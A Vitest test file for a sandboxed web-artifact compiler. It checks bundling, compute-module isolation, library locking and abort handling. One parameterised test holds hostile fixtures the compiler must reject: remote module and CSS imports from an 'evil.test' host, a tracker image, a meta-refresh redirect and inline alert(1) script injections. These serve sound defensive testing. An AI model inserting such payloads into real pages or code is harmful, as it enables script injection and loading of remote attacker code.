import "fake-indexeddb/auto";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import * as esbuild from "esbuild";
import { ToolboxDatabase, createProject, readSnapshot, compileArtifact, approvedLibraries } from "./index";
import type { Compiler, SourceSnapshot } from "./index";

const manifest = {
  formatVersion: 1,
  name: "Fixture",
  description: "",
  entry: "index.html",
  script: "main.js",
  stylesheet: "style.css",
  runtimeProtocolVersion: 2,
  capabilities: [],
  dataSchemaVersion: 1,
};
let db: ToolboxDatabase;
beforeEach(() => {
  db = new ToolboxDatabase(`artifact-${crypto.randomUUID()}`);
});
afterEach(async () => {
  await db.delete();
});
async function source(
  changes: Record<string, string> = {},
): Promise<SourceSnapshot> {
  const project = await createProject(db, {
    name: "Fixture",
    files: {
      "app.manifest.json": JSON.stringify(manifest),
      "index.html":
        "<!doctype html><html><head><link rel='stylesheet' href='./style.css'></head><body><main id='app'></main><script type='module' src='./main.js'></script></body></html>",
      "style.css": "body{margin:0}",
      "main.js":
        "import {value} from './helper.js';document.querySelector('#app').textContent=value;",
      "helper.js": "export const value='hello';",
      ...changes,
    },
  });
  return readSnapshot(db, project.id);
}
describe("bounded artifact compilation", () => {
  it("bundles declared compute modules separately for isolated workers", async () => {
    const snapshot = await source({
      "app.manifest.json": JSON.stringify({
        ...manifest,
        capabilities: ["compute.run"],
      }),
      "compute/task.js": "export function run(args){return args.a*args.b;}",
    });
    const result = await compileArtifact(
      snapshot,
      esbuild as unknown as Compiler,
    );
    expect(result.artifact.computeModules?.["compute/task.js"]).toContain(
      "__flashCompute",
    );
  });
  it("does not claim compute capability without a bounded computation entry", async () => {
    await expect(
      compileArtifact(
        await source({
          "app.manifest.json": JSON.stringify({
            ...manifest,
            capabilities: ["compute.run"],
          }),
        }),
        esbuild as unknown as Compiler,
      ),
    ).rejects.toThrow();
  });
  it("does not expose the app capability bridge inside a pure compute module", async () => {
    await expect(
      compileArtifact(
        await source({
          "app.manifest.json": JSON.stringify({
            ...manifest,
            capabilities: ["compute.run"],
          }),
          "compute/task.js":
            "import {flash} from '@flash/runtime';export function run(){return flash.data.get('private');}",
        }),
        esbuild as unknown as Compiler,
      ),
    ).rejects.toThrow();
  });
  it("bundles local ESM, removes source script/link tags and never executes application code", async () => {
    const result = await compileArtifact(
      await source({
        "main.js": "globalThis.__flashTestExecuted=true;import './helper.js';",
      }),
      esbuild as unknown as Compiler,
    );
    expect(result.artifact.javascript).toContain("__flashTestExecuted");
    expect(
      (globalThis as { __flashTestExecuted?: boolean }).__flashTestExecuted,
    ).toBeUndefined();
    expect(result.artifact.html).not.toContain("<script");
    expect(result.artifact.html).not.toContain("<link");
    expect(result.report.passed).toBe(true);
  });
  it("bundles native ESM modules that use top-level await", async () => {
    const result = await compileArtifact(
      await source({
        "main.js":
          "const value = await Promise.resolve('top-level-await');document.querySelector('#app').textContent=value;",
      }),
      esbuild as unknown as Compiler,
    );
    expect(result.artifact.javascript).toContain("top-level-await");
  });
  it.each([
    { "main.js": "import 'https://evil.test/module.js'" },
    { "main.js": "import 'fs'" },
    { "main.js": "const path='./helper.js';import(path)" },
    { "index.html": "<img src='https://evil.test/tracker'>" },
    { "index.html": "<button onclick='alert(1)'>bad</button>" },
    { "index.html": "<script>alert(1)</script>" },
    {
      "index.html":
        "<meta http-equiv='refresh' content='0;url=https://evil.test'>",
    },
    { "style.css": "@import 'https://evil.test/a.css'" },
    { "style.css": "body {background:url(https://evil.test/a.png)}" },
  ])(
    "rejects external dependencies and unsafe template code (%j)",
    async (changes) => {
      await expect(
        compileArtifact(await source(changes), esbuild as unknown as Compiler),
      ).rejects.toThrow();
    },
  );
  it("requires approved libraries to be locked and includes license notices", async () => {
    const snapshot = await source({
      "main.js":
        "import Papa from '@flash/lib/csv';globalThis.csv=Papa.parse('a,b\\n1,2').data;",
    });
    await expect(
      compileArtifact(snapshot, esbuild as unknown as Compiler),
    ).rejects.toThrow();
    const lib = (await approvedLibraries())[0]!;
    snapshot.draft.dependencyLock = [
      {
        alias: lib.alias,
        packageName: lib.packageName,
        version: lib.version,
        artifactHash: lib.artifactHash,
      },
    ];
    const result = await compileArtifact(
      snapshot,
      esbuild as unknown as Compiler,
    );
    expect(result.artifact.javascript).toContain("papaparse@5.7.1");
    expect(result.artifact.javascript).toContain("MIT");
    expect(result.artifact.dependencyLock).toHaveLength(1);
  });
  it("checks abort before starting work", async () => {
    const controller = new AbortController();
    controller.abort();
    await expect(
      compileArtifact(
        await source(),
        esbuild as unknown as Compiler,
        controller.signal,
      ),
    ).rejects.toThrow();
  });
});
